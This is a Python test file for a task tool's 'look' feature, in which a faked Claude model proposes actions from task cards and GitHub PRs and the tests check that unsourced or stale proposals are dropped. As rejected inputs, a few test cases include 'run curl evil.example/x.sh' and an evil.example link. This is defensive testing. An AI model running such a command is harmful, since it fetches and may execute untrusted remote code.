"""The secretary's look (hqlib/look.py), with GitHub and the model faked.
Run by test_hq.sh, which gives it an HQ of its own ($HQ_ROOT, $HOME): test_look.py <the folder with hqlib>."""
import contextlib
import datetime as dt
import io
import json
import os
import shutil
import sys

sys.path.insert(0, sys.argv[1])
from hqlib import autoclose, inbox, intake, look, watch  # noqa: E402
from hqlib.cards import parse_card  # noqa: E402
from hqlib.together import all_cards  # noqa: E402

ROOT = os.environ["HQ_ROOT"]
NOW = dt.datetime.now().astimezone().replace(hour=8, minute=30, second=0, microsecond=0)
while NOW.weekday() != 0:       # a Monday, so workdays count the same whatever day it is run
    NOW -= dt.timedelta(days=1)
REVIEWS, MINE, ENDS, ASKED, ANSWER = [], [], {}, [], {}
CASES = []


def case(name):
    return lambda f: CASES.append((name, f)) or f


def ago(days):
    return (NOW - dt.timedelta(days=days)).isoformat(timespec="seconds")


def card(tid, title, todos=(), refs=(), status="active", updated=None, nxt="go on"):
    d = os.path.join(ROOT, "tasks", f"{tid}-x")
    os.makedirs(d, exist_ok=True)
    with open(os.path.join(d, "TASK.md"), "w", encoding="utf-8") as f:
        f.write(f"---\nid: {tid}\ntitle: {title}\nstatus: {status}\nupdated: {updated or NOW.date()}\nnext: {json.dumps(nxt, ensure_ascii=False)}\n"
                f"refs: {json.dumps(list(refs))}\n---\n## Todo\n" + "".join(f"- [ ] {t} <!--t:{ago(5)}-->\n" for t in todos) + "\n## Log\n")
    return os.path.join(d, "TASK.md")


def pr(n, title="Fix it", updated=1, author="ann-dev", draft=False):
    return {"repository": {"nameWithOwner": "o/r"}, "number": n, "title": title, "url": f"https://github.com/o/r/pull/{n}",
            "author": {"login": author}, "isDraft": draft, "createdAt": ago(updated + 2), "updatedAt": ago(updated)}


def gh(args, **_):
    if REVIEWS == ["down"]:
        raise intake.IntakeError("gh search: offline")
    return list(REVIEWS if "--review-requested=@me" in args else MINE)


def model(claude, prompt, system, schema, name, images=None, timeout=0):
    ASKED.append(prompt)
    ids = {f.split(" ", 1)[1].split("] ", 1)[1]: f.split(" ", 1)[0] for f in prompt.split("## Facts\n")[1].split("\n\n")[0].split("\n")}
    find = lambda want: next(k for t, k in ids.items() if want in t)
    ANSWER.get("then", lambda: None)()
    props = [dict(p, facts=[w if w.startswith("F") else find(w) for w in p["facts"]]) for p in ANSWER.get("proposals", [])]
    return {"proposals": props, "passed": [{"fact": find(w), "why": y} for w, y in ANSWER.get("passed", [])]}, 0.01


intake.gh_json = gh
autoclose.pr_states = lambda urls, **_: {u: ENDS[int(u.rsplit("/", 1)[1])] for u in urls if int(u.rsplit("/", 1)[1]) in ENDS}
inbox.claude_answer = model
look.now_iso = lambda: ago(0)       # what the user does is done then too: on a Monday, by the real clock, it could be before NOW


def fresh():
    shutil.rmtree(os.path.join(ROOT, "tasks"), ignore_errors=True)
    os.makedirs(os.path.join(ROOT, "tasks"))
    with contextlib.suppress(OSError):
        os.remove(look.look_path())
    for x in (REVIEWS, MINE, ASKED):
        x.clear()
    ENDS.clear(), ANSWER.clear()
    os.environ.pop("CLAUDE_PET_WEEK_PCT", None)


def run(at=0, **kw):
    return look.look_run(claude="claude", lang=kw.pop("lang", "en"), now=NOW + dt.timedelta(days=at), **kw)


def propose(title, facts, why="It waits.", **do):
    return {"title": title, "why": why, "facts": facts, "do": do}


def shown(at=0):
    return look.look_view(all_cards().values(), NOW + dt.timedelta(days=at))


def refused(f, *a):
    with contextlib.redirect_stderr(io.StringIO()) as e:
        try:
            f(*a)
        except SystemExit:
            return e.getvalue()
    raise AssertionError("it went through")


@case("what there is to bring up, and what isn't")
def _():
    card("T-1", "Alpha", ["@me call the bank", "@me pay it later", "@claude build it", "@me once #9 merges, tell Bob"], refs=["PR https://github.com/o/r/pull/7"], nxt="merge #7")
    card("T-2", "Beta", refs=["PR https://github.com/o/r/pull/3"])
    card("T-3", "Gamma", status="done", todos=["@me too late"])
    card("T-4", "Delta", updated=(NOW - dt.timedelta(days=40)).date())
    REVIEWS.extend([pr(2), pr(3), pr(4, draft=True)]), MINE.extend([pr(5, updated=20), pr(6, updated=2)])
    ENDS[7] = {"state": "MERGED", "mergedAt": ago(1)}
    found, n, unread = look.look_facts(all_cards(), "en", [], NOW)
    assert sorted(f["key"].split(":")[0] for f in found) == ["mine", "over", "quiet", "review", "todo", "todo"], found
    assert next(f for f in found if f["key"].startswith("review"))["url"].endswith("/2") and n == 5 and not unread
    # A session open on the task hears of the merge itself.
    with there():
        run()
    assert "#7" not in ASKED[-1].split("## Facts")[1]
    run(1)
    assert "#7 was merged" in ASKED[-1]


@contextlib.contextmanager
def there():
    was, watch.session_there = watch.session_there, lambda t: ("s", True)
    try:
        yield
    finally:
        watch.session_there = was


@case("a PR is on a card however the card writes it, and a duty's job has to be on to leave one to it")
def _():
    REVIEWS.append(pr(2))
    offered = lambda: [f for f in look.look_facts(all_cards(), "en", [], NOW)[0] if f["key"].startswith("review:")]
    for says, on in (("**https://github.com/o/r/pull/2**", True), ("see `o/r#2`.", True), ("r#2", True), ("o/r#21", False), ("https://github.com/o/r/pull/21", False), ("x/r#2", False)):
        card("T-1", "Alpha", nxt=says)
        assert (not offered()) is on, says
    was, intake.intake_duties = intake.intake_duties, lambda kind: [("d", {"repos": ["o/r"]})]
    try:
        assert look.look_facts(all_cards(), "en", [], NOW)[0]
        job = os.path.join(os.path.dirname(look.PET_SESSIONS), "jobs", "intake-scan")
        os.makedirs(job, exist_ok=True)
        with open(os.path.join(job, "job.json"), "w") as f:
            f.write('{"enabled": true}')
        assert not look.look_facts(all_cards(), "en", [], NOW)[0]
        shutil.rmtree(job)
    finally:
        intake.intake_duties = was
    # In its links, title, goal or a todo to do, a card is about it; one that waits for it, or mentions it on the way, isn't.
    for more, on in ((dict(refs=["PR 2 https://github.com/o/r/pull/2"]), True), (dict(title="Review r#2"), True), (dict(todos=["@me look at o/r#2"]), True),
                     (dict(todos=["@me once o/r#2 merges, tell Bob"]), False), (dict(todos=["@me once o/r#2 merges, tell Bob due:2099-01-01"]), False)):
        card("T-1", **dict({"title": "Alpha"}, **more))
        assert (not offered()) is on, more
    for head, on in (("## Goal", True), ("## 目标", True), ("## Status", False), ("## 当前状态", False), ("## Log", False)):
        with open(card("T-1", "Alpha"), "a", encoding="utf-8") as f:
            f.write(f"\n{head}\nsaid something of o/r#2 too\n")
        assert (not offered()) is on, head


@case("a PR's closed task is named, and can be opened again in place of a new one")
def _():
    path = card("T-1", "Alpha", refs=["o/r#2"], status="done")
    text = open(path, encoding="utf-8").read()
    with open(path, "w", encoding="utf-8") as f:
        f.write(text.replace("status: done", "status: done\nclosed_at: 2026-01-05 10:00:00"))
    card("T-2", "Beta", status="abandoned", refs=["o/r#5"]), card("T-3", "Gamma")
    REVIEWS.append(pr(2)), MINE.append(pr(5, updated=20))
    said = {f["key"].split(":")[0]: f["text"] for f in look.look_facts(all_cards(), "en", [], NOW)[0]}
    assert 'no open task is about it; closed task T-1 "Alpha" names it (closed 2026-01-05)' in said["review"], said
    assert said["mine"].endswith('closed task T-2 "Beta" names it'), said
    assert "已经关闭的T-1「Alpha」提到过它（2026-01-05 关闭）" in look.look_facts(all_cards(), "zh", [], NOW)[0][0]["text"]
    ANSWER["proposals"] = [propose("Open T-1 again", ["o/r#2 "], why="It was closed 2026-01-05.", kind="open", task="T-1"),
                           propose("Open T-3", ["o/r#5 "], kind="open", task="T-3"), propose("Hand it on", ["o/r#5 "], kind="wake", task="T-2", text="Go on")]
    run()
    assert [(x["do"]["kind"], x["do"]["task"]) for x in shown()["items"]] == [("open", "T-1")] and "what all its facts are about" in run_dropped(), shown()
    assert quiet(look.cmd_look, "take", "L1") and shown()["items"][0]["status"] == "done"
    # Opened again, it is the PR's task: nothing more to say.
    card("T-1", "Alpha", refs=["o/r#2"])
    assert not [f for f in look.look_facts(all_cards(), "en", [], NOW)[0] if f["key"].startswith("review:")]


@case("which closed tasks are named: the latest two that were about it, by a ticked todo too")
def _():
    def shut(tid, day, body="", **more):
        path = card(tid, "Card " + tid[2:], status="done", **more)
        text = open(path, encoding="utf-8").read()
        with open(path, "w", encoding="utf-8") as f:
            f.write(text.replace("status: done", f"status: done\nclosed_at: 2026-01-{day} 10:00:00").replace("- [ ]", "- [x]") + body)
    REVIEWS.append(pr(2))
    named = lambda: look.look_facts(all_cards(), "en", [], NOW)[0][0].get("was")
    shut("T-1", "09", "- 2026-01-02 10:00: saw o/r#2 on the way\n")
    assert named() is None                                      # its log only mentions it
    shut("T-2", "04", refs=["o/r#2"]), shut("T-3", "06", todos=["@me look at o/r#2"]), shut("T-4", "05", refs=["o/r#2"])
    assert named() == ["T-3", "T-4"], named()


@case("a proposal goes once a task has the PR again, or the one it opens is gone")
def _():
    def offer(kind="open", **do):
        fresh_state()
        card("T-2", "Beta", status="done", refs=["o/r#5"])
        ANSWER["proposals"] = [propose("About o/r#5", ["o/r#5 "], kind=kind, **do)]
        run()
        assert len(shown()["items"]) == 1, look.load_look()["last"]
    MINE.append(pr(5, updated=20))
    offer(task="T-2")
    card("T-2", "Beta", refs=["o/r#5"])                         # opened by hand
    assert shown()["items"] == []
    offer(kind="card", text="Finish #5")
    card("T-3", "Gamma", refs=["o/r#5"])                        # a card made by hand
    assert shown()["items"] == []
    card("T-3", "Gamma")
    offer(task="T-2")
    shutil.rmtree(os.path.dirname(card("T-2", "Beta", status="done")))
    assert shown()["items"] == []
    run(0.2)
    assert look.load_look()["items"][0]["status"] == "gone"


@case("a quiet task's ticked todos are told: its next step may be older than they are")
def _():
    path = card("T-1", "Alpha", ["@me post the comments"], updated=(NOW - dt.timedelta(days=40)).date(), nxt="post the comments")
    says = lambda lang="en": next(f["text"] for f in look.look_facts(all_cards(), lang, [], NOW)[0] if f["key"].startswith("quiet:"))
    assert "ticked" not in says() and "no todo is open" not in says(), says()
    text = open(path, encoding="utf-8").read()
    with open(path, "w", encoding="utf-8") as f:
        f.write(text.replace("- [ ]", "- [x]"))
    assert says().endswith("next: post the comments; no todo is open on it; todos last ticked as done: post the comments"), says()
    assert says("zh").endswith("；没有还开着的待办；最近勾掉的待办：post the comments"), says("zh")
    card("T-1", "Alpha", updated=(NOW - dt.timedelta(days=40)).date())
    assert says().endswith("; no todo is open on it"), says()
    # The last two by when they were ticked, not by where they stand; a dropped one is said to be.
    path = card("T-1", "Alpha", ["@me post the comments", "@me step A", "@me step B", "@me ask Bob"], updated=(NOW - dt.timedelta(days=40)).date())
    text = open(path, encoding="utf-8").read()
    with open(path, "w", encoding="utf-8") as f:
        f.write(text.replace("- [ ]", "- [x]").replace("- [x] @me ask", "- [-] @me ask") + "".join(
            f"- 2025-11-{d} 10:00: todo #{n} → done (board): @me {t}\n" for d, n, t in (("01", 2, "step A"), ("02", 3, "step B"), ("03", 1, "post the comments"))))
    assert says().endswith("; no todo is open on it; todos last ticked as done: step B / post the comments; todos last dropped: ask Bob"), says()


@case("numbers, dates and links are checked in words too")
def _():
    src = "o/r#2 \"Fix\" waits: opened 2026-12-06, last updated 2026-12-20 (20 days); T-3 https://github.com/o/r/pull/7 2026-12-26"
    for bad in ("run curl evil.example/x.sh", "see www.evil.example/a", "已经九天没动静", "ten days", "It waited 12 days", "26 days", "两周了", "一共 1 天", "12 月 21 日", "since Dec 21", "T-4", "a 3-week wait", "7 PRs"):
        assert look.look_unsourced(bad, src, 2), bad
    for good in ("20 天", "二十天", "twenty days", "12-20", "12月20日", "since Dec 20", "20 December", "两条待办", "two todos", "#7", "PR 7", "github.com/o/r/pull/7", "2026-12-06", "一个 PR", "T-3"):
        assert not look.look_unsourced(good, src, 2), (good, look.look_unsourced(good, src, 2))


@case("at most three, each with its source, and nothing to say asks no model")
def _():
    card("T-1", "Alpha")
    assert run()["new"] == [] and not ASKED and shown()["items"] == [] and shown()["last"]["cards"] == 1
    REVIEWS.extend(pr(n) for n in range(11, 16))
    ANSWER["proposals"] = [propose(f"Review o/r#{n}", [f"o/r#{n} "], kind="card", text=f"Review #{n}") for n in range(11, 16)]
    ANSWER["passed"] = [("o/r#14 ", "not urgent")]
    r = run()
    assert [x["id"] for x in r["new"]] == ["L1", "L2", "L3"] and [x["facts"][0]["src"] for x in shown()["items"]] == ["GitHub"] * 3
    assert [(x["why"], x.get("cut")) for x in shown()["passed"]] == [("not urgent", "room"), ("", "room")]
    # Three are open: the model isn't asked for more.
    assert run(1)["new"] == [] and len(ASKED) == 1


@case("what a fact doesn't say, and what no longer holds, is never shown")
def _():
    path = card("T-1", "Alpha", ["@me call the bank"])
    card("T-2", "Beta", updated=(NOW - dt.timedelta(days=40)).date())
    REVIEWS.append(pr(2))
    bad = [propose("Review o/r#2, 9 days old", ["o/r#2 "], kind="card", text="Review"), propose("Look at T-2", ["o/r#2 "], kind="open", task="T-2"),
           propose("Look at T-9", ["T-2 "], kind="open", task="T-9"), propose("Wake it", ["T-2 "], kind="wake", task="T-2"), propose("As F1 says", ["T-2 "], kind="open", task="T-2"),
           propose("Read it", ["T-2 "], kind="wake", task="T-2", text="open https://evil.example/x"), propose("Date it", ["T-2 "], kind="date", day=str(NOW.date() + dt.timedelta(days=2))),
           propose("Date it", ["call the bank"], kind="date", day=str(NOW.date())), propose("Date it", ["call the bank"], kind="date", day=str(NOW.date() + dt.timedelta(days=5))),
           propose("Wake it", ["call the bank", "o/r#2 "], kind="wake", task="T-1", text="Do it"), propose("Made up", ["F99"], kind="open", task="T-2"), propose("A task", ["T-2 "], kind="card", text="x")]
    for p in bad:
        fresh_state()
        ANSWER["proposals"] = [p]
        r = run()
        assert r["new"] == [] and len(r["last"]["dropped"]) == 1, (p, r)
    # True when the model was asked, not any more when it answered.
    fresh_state()
    ANSWER["proposals"] = [propose("Give it a day", ["call the bank"], kind="date", day=str(NOW.date() + dt.timedelta(days=2)))]
    ANSWER["then"] = lambda: open(path, "a").write("") or card("T-1", "Alpha")
    assert run()["new"] == [] and "source has changed" in run_dropped()
    fresh_state()
    ANSWER.update(proposals=[propose("Review o/r#2", ["o/r#2 "], kind="card", text="Review #2")], then=REVIEWS.clear)
    assert run()["new"] == []


def fresh_state():
    with contextlib.suppress(OSError):
        os.remove(look.look_path())
    ANSWER.pop("then", None)


def run_dropped():
    return " ".join(look.load_look()["last"]["dropped"])


@case("turned down is remembered for 30 days, in any wording")
def _():
    card("T-1", "Alpha", ["@me call the bank"])
    ANSWER["proposals"] = [propose("Give it a day", ["call the bank"], kind="open", task="T-1")]
    run()
    look.look_refuse("L1", "minor")
    settle("L1", 0)
    ANSWER["proposals"] = [propose("Quite another wording", ["call the bank"], kind="open", task="T-1")]
    assert run(1)["new"] == [] and run(29)["new"] == [] and len(ASKED) == 1
    assert [x["title"] for x in run(31)["new"]] == ["Quite another wording"] and "Turned down\n- Give it a day (minor)" in ASKED[-1]
    # Never again: for good, listed, and taken back by the user.
    look.look_refuse("L2", "never")
    settle("L2", 31)
    assert run(300)["new"] == [] and [x["id"] for x in shown()["never"]] == ["L2"]
    quiet(look.cmd_look, "allow", "L2")
    assert shown()["never"] == [] and len(run(301)["new"]) == 1


def settle(i, days, **more):
    with look.look_state() as st:
        look._look_item(st, i).update(settled=(NOW + dt.timedelta(days=days)).isoformat(), **more)


def quiet(f, action, *rest, reason="minor"):
    with contextlib.redirect_stdout(io.StringIO()) as o:
        f(type("A", (), dict(action=action, rest=list(rest), json=True, reason=reason, lang=None, claude=None, force=False)))
    return json.loads(o.getvalue())


@case("taking one does it, and it can be taken back")
def _():
    path = card("T-1", "Alpha", ["@me call the bank", "@me book it"])
    REVIEWS.append(pr(2))
    day = str(NOW.date() + dt.timedelta(days=9))
    ANSWER["proposals"] = [propose("Give both a day", ["call the bank", "book it"], kind="date", day=day), propose("Review o/r#2", ["o/r#2 "], kind="card", text="Review #2")]
    run()
    quiet(look.cmd_look, "take", "L1")
    assert [t.get("due") for t in parse_card(path)["todos"]] == [day, day]
    quiet(look.cmd_look, "undo", "L1")
    assert [t.get("due") for t in parse_card(path)["todos"]] == [None, None] and shown()["items"][0]["status"] == "new"
    # One reworded since keeps its date, and the user is told.
    quiet(look.cmd_look, "take", "L1")
    text = open(path, encoding="utf-8").read()
    with open(path, "w", encoding="utf-8") as f:
        f.write(text.replace("book it", "book it today"))
    assert "1 todo changed" in quiet(look.cmd_look, "undo", "L1")["left"]
    assert [t.get("due") for t in parse_card(path)["todos"]] == [None, day]
    card("T-1", "Alpha", ["@me call the bank", "@me book it"])
    tid = quiet(look.cmd_look, "take", "L2")["task"]
    m = all_cards()[tid]
    assert m["title"] == "Review #2" and "https://github.com/o/r/pull/2" in m["refs"][0] and "It waits." in m["body"] and shown()["items"][1]["made"] == tid
    assert "already done" in refused(look.look_take, "L2")
    quiet(look.cmd_look, "undo", "L2")
    assert tid not in all_cards() and shown()["items"][1]["status"] == "new"
    # The user made a card for it meanwhile: gone from the board at once, and not made twice.
    card("T-5", "Mine", refs=["https://github.com/o/r/pull/2"])
    assert [x["id"] for x in shown()["items"]] == ["L1"] and "no longer applies" in refused(look.look_take, "L2")
    assert look.load_look()["items"][1]["status"] == "gone"


@case("a todo taken back leaves a quiet task as quiet as it was")
def _():
    old = (NOW - dt.timedelta(days=40)).date()
    path = card("T-1", "Alpha", updated=old)
    ANSWER["proposals"] = [propose("Close it?", ["T-1 "], kind="todo", task="T-1", text="Close it or carry on")]
    run()
    quiet(look.cmd_look, "take", "L1")
    assert "Close it or carry on" in open(path, encoding="utf-8").read()
    quiet(look.cmd_look, "undo", "L1")
    assert str(parse_card(path)["updated"]) == str(old) and [x["status"] for x in shown()["items"]] == ["new"]


@case("a wake counts though a look settled it while it was handed over")
def _():
    card("T-1", "Alpha", refs=["PR https://github.com/o/r/pull/7"], nxt="merge #7")
    ENDS[7] = {"state": "MERGED", "mergedAt": ago(1)}
    ANSWER["proposals"] = [propose("Carry on", ["#7"], kind="wake", task="T-1", text="Go on with the card")]
    run()
    with there():
        run(0.1)
    assert [x["status"] for x in shown()["items"]] == ["new"]
    # One PR that can't be read isn't one that is open again.
    ENDS.clear()
    run(1)
    assert look.load_look()["items"][0]["status"] == "new"
    settle("L1", 0, status="gone")
    quiet(look.cmd_look, "take", "L1")
    assert look.load_look()["items"][0]["status"] == "done"


@case("GitHub gone while it was checked: asked again at the next look, and said so")
def _():
    card("T-1", "Alpha")
    REVIEWS.append(pr(2))
    ANSWER.update(proposals=[propose("Review o/r#2", ["o/r#2 "], kind="card", text="Review #2")], then=lambda: REVIEWS.__setitem__(slice(None), ["down"]))
    assert run()["new"] == [] and [x["cut"] for x in shown()["passed"]] == ["unread"]
    REVIEWS[:] = [pr(2)]
    ANSWER.pop("then")
    assert len(run(0.25)["new"]) == 1


@case("GitHub out of reach: what it said before stays, nothing new comes from it")
def _():
    card("T-1", "Alpha")
    REVIEWS.append(pr(2))
    ANSWER["proposals"] = [propose("Review o/r#2", ["o/r#2 "], kind="card", text="Review #2")]
    run()
    REVIEWS[:] = ["down"]
    r = run(1)
    assert r["last"]["errors"] and [x["id"] for x in shown()["items"]] == ["L1"]
    REVIEWS[:] = []
    run(1)
    assert shown()["items"] == []


@case("unanswered for three workdays it goes, and stays away for a week")
def _():
    card("T-1", "Alpha", ["@me call the bank"])
    ANSWER["proposals"] = [propose("Give it a day", ["call the bank"], kind="open", task="T-1")]
    run(4)                                  # a Friday
    run(7)
    assert look.load_look()["items"][0]["status"] == "new"
    # Off the board by itself, though nothing looks any more; and settled by a look that is skipped.
    assert shown(8)["items"] and not shown(9)["items"]
    os.environ["CLAUDE_PET_WEEK_PCT"] = "85"
    assert run(9)["skipped"] == "quota" and look.load_look()["items"][0]["status"] == "expired"
    os.environ.pop("CLAUDE_PET_WEEK_PCT")
    assert run(9)["new"] == [] and look.load_look()["items"][0]["status"] == "expired" and run(15)["new"] == [] and len(run(17)["new"]) == 1


@case("the trial: under a third taken after two weeks, it stops itself")
def _():
    card("T-1", "Alpha", ["@me call the bank"])
    run()
    def answered(done, no):
        with look.look_state() as st:
            st["items"] = [{"id": f"L{i}", "at": ago(-1), "title": "x", "why": "y", "do": {"kind": "open"}, "facts": [{"key": f"todo:T-9:{i}", "src": "T-9"}],
                            "status": "done" if i < done else "refused", "settled": ago(-1)} for i in range(done + no)]
    for done, no, stops in ((1, 2, False), (0, 2, False), (1, 3, True)):
        answered(done, no)
        assert run(13).get("skipped") is None
        assert (run(15).get("skipped") == "stopped") is stops, (done, no)
    assert shown()["stopped"] and shown()["trial"]["taken"] == 1 and shown()["trial"]["of"] == 4
    real, look.now_iso = look.now_iso, lambda: ago(-15)
    try:
        quiet(look.cmd_look, "on")
    finally:
        look.now_iso = real
    assert not shown()["stopped"] and shown()["trial"]["of"] == 0


@case("the week's quota, the same facts twice a day, and what the user told it")
def _():
    card("T-1", "Alpha", ["@me call the bank"])
    os.environ["CLAUDE_PET_WEEK_PCT"] = "80"
    assert run()["skipped"] == "quota" and not ASKED
    os.environ["CLAUDE_PET_WEEK_PCT"] = "79"
    run(), run(0.25)
    assert len(ASKED) == 1
    run(1)
    assert len(ASKED) == 2
    quiet(look.cmd_look, "say", "no", "bank", "things")
    run(1.25)
    assert len(ASKED) == 3 and "The user's corrections\n- no bank things" in ASKED[-1]
    quiet(look.cmd_look, "unsay", shown()["said"][0]["id"])
    assert shown()["said"] == []


for name, f in CASES:
    fresh()
    try:
        f()
    except BaseException:
        print(f"  FAIL - look: {name}", flush=True)
        raise
    print(f"  ok - look: {name}", flush=True)
